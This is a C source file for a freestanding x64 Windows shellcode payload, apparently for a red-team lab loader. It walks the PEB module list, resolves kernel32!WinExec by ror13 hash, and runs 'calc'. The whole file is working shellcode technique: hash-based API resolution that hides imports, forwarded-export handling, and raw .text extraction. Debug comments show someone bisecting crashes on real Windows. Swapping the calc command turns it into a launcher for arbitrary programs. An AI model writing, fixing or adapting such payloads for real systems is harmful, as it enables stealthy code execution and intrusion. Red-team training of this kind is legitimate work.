/* payload_calccmd.c - freestanding x64 payload: resolve kernel32!WinExec
 * by ror13 hash (same technique as the loader runtime) and run "calc".
 * Built with x86_64-w64-mingw32-gcc -nostdlib -O2; .text extracted raw.
 * Authorized school red-team lab use ONLY.
 */
typedef unsigned int u32;
typedef unsigned long long u64;
typedef u64 SIZE_T;
typedef void* HANDLE;
typedef long NTSTATUS;

static u32 wf_hash(const unsigned char* d, unsigned n) {
    u32 h = 0;
    while (n--) { h = (h >> 13) | (h << 19); h += *d++; }
    return h;
}

static u32 wf_hash_upper_utf16(const unsigned short* s, unsigned chars) {
    unsigned char buf[256];
    unsigned i;
    if (chars > 128) chars = 128;
    for (i = 0; i < chars; i++) {
        unsigned short c = s[i];
        if (c >= 'a' && c <= 'z') c -= 32;
        buf[2 * i] = (unsigned char)(c & 0xFF);
        buf[2 * i + 1] = (unsigned char)(c >> 8);
    }
    return wf_hash(buf, chars * 2);
}

typedef struct { unsigned short Len, Max; unsigned long long Buf; } WF_US;
static unsigned long long wf_find_module(u32 name_hash) {
    unsigned long long peb, ldr, head, e;
    /* AT&T syntax: destination first operand — gs:[0x60] into peb (same as runtime.c) */
    __asm__ volatile ("mov %%gs:0x60, %0" : "=r"(peb) :: "memory");
    if (!peb) return 0;
    ldr = *(unsigned long long*)(peb + 0x18);
    if (!ldr) return 0;
    head = ldr + 0x20;
    for (e = *(unsigned long long*)head; e && e != head; e = *(unsigned long long*)e) {
        WF_US* bn = (WF_US*)(e + 0x48);
        unsigned long long dllbase = *(unsigned long long*)(e + 0x20);
        if (!bn->Buf || bn->Len < 2 || bn->Len > 520) continue;
        if (wf_hash_upper_utf16((const unsigned short*)bn->Buf, bn->Len / 2) == name_hash)
            return dllbase;
    }
    return 0;
}

static unsigned wf_len(const char* s) { unsigned n = 0; while (s[n]) n++; return n; }

static unsigned long long wf_find_func_deep(unsigned long long base, u32 fh, int depth) {
    unsigned char* b = (unsigned char*)base;
    unsigned e_lfanew, exp_rva, dir_start, dir_end, i;
    unsigned long long exp, names, ords, funcs;
    if (!b || depth > 3) return 0;
    if (*(unsigned short*)b != 0x5A4D) return 0;
    e_lfanew = *(unsigned*)(b + 0x3C);
    if (*(unsigned*)(b + e_lfanew) != 0x00004550) return 0;
    exp_rva = *(unsigned*)(b + e_lfanew + 0x18 + 0x70);
    if (!exp_rva) return 0;
    exp = (unsigned long long)b + exp_rva;
    dir_start = exp_rva;
    dir_end = exp_rva + *(unsigned*)(b + e_lfanew + 0x18 + 0x70 + 4);
    names = (unsigned long long)b + *(unsigned*)(exp + 0x20);
    ords  = (unsigned long long)b + *(unsigned*)(exp + 0x24);
    funcs = (unsigned long long)b + *(unsigned*)(exp + 0x1c);
    for (i = 0; i < *(unsigned*)(exp + 0x18); i++) {
        const char* nm = (const char*)(b + *(unsigned*)(names + i * 4));
        if (wf_hash((const unsigned char*)nm, wf_len(nm)) == fh) {
            unsigned rva = *(unsigned*)(funcs + (*(unsigned short*)(ords + i * 2)) * 4);
            unsigned char* p = b + rva;
            if (rva >= dir_start && rva < dir_end) {
                /* forwarded: "MODULE.Function" */
                char fbuf[64];
                const char* dot = fbuf;
                unsigned k = 0, ml;
                unsigned long long fbase;
                unsigned short wide[80];
                unsigned w = 0;
                while (p[k] && k < sizeof(fbuf) - 1) { fbuf[k] = p[k]; k++; }
                fbuf[k] = 0;
                while (*dot && *dot != '.') dot++;
                if (!*dot) return 0;
                ml = (unsigned)(dot - fbuf);
                for (k = 0; k < ml; k++) {
                    unsigned short c = (unsigned char)fbuf[k];
                    if (c >= 'a' && c <= 'z') c -= 32;
                    wide[w++] = c;
                }
                wide[w++] = '.'; wide[w++] = 'D'; wide[w++] = 'L'; wide[w++] = 'L';
                fbase = wf_find_module(wf_hash_upper_utf16(wide, w));
                if (!fbase) return 0;
                return wf_find_func_deep(fbase, wf_hash((const unsigned char*)(dot + 1), wf_len(dot + 1)), depth + 1);
            }
            return (unsigned long long)p;
        }
    }
    return 0;
}

/* status codes shown by the loader's debug wrapper:
   1 = kernel32 not found, 2 = WinExec not found, 3 = WinExec called OK.
   progress slot (CreateThread param, rcx): 1=k32 found, 2=fn found, 3=called.
   0 = crashed before returning (no box) */

/* resolve user32!MessageBoxA with the same walker and show live values
   BEFORE the risky call, so a fatal exit can't hide them */
typedef int (*msgbox_t)(void*, const char*, const char*, unsigned);

static void wf_zhex(char* p, unsigned long long v) {
    int i;
    for (i = 15; i >= 0; i--) { unsigned n = (unsigned)(v & 0xF); p[i] = n < 10 ? '0' + n : 'A' + n - 10; v >>= 4; }
}

static void wf_zbox(msgbox_t mb, const char* line1, unsigned long long v) {
    char m[48];
    unsigned i = 0;
    while (line1[i] && i < 16) { m[i] = line1[i]; i++; }
    wf_zhex(m + i, v);
    m[i + 16] = 0;
    if (mb) mb(0, m, "wf-pl", 0);
}

/* BISECT VARIANT B: NO ctx, NO wf_stage, NO logging — pure resolve+call.
   If this still dies, the fault is in the walk/resolve logic on real Windows. */
unsigned long long wf_entry_point(void) {
    static const unsigned char kname[] __attribute__((section(".text$wf_zdata"))) = {
        'K',0,'E',0,'R',0,'N',0,'E',0,'L',0,'3',0,'2',0,
        '.',0,'D',0,'L',0,'L',0
    };
    static const unsigned char fname[] __attribute__((section(".text$wf_zdata"))) = { 'W','i','n','E','x','e','c',0 };
    static const char cmd[] __attribute__((section(".text$wf_zdata"))) = { 'c','a','l','c',0 };
    unsigned long long k32, fn;
    typedef unsigned long long (*winexec_t)(const char*, unsigned);
    k32 = wf_find_module(wf_hash_upper_utf16((const unsigned short*)kname, 12));
    if (!k32) return 1;
    fn = wf_find_func_deep(k32, wf_hash(fname, 7), 0);
    if (!fn) return 2;
    ((winexec_t)fn)(cmd, 5);
    return 3;
}
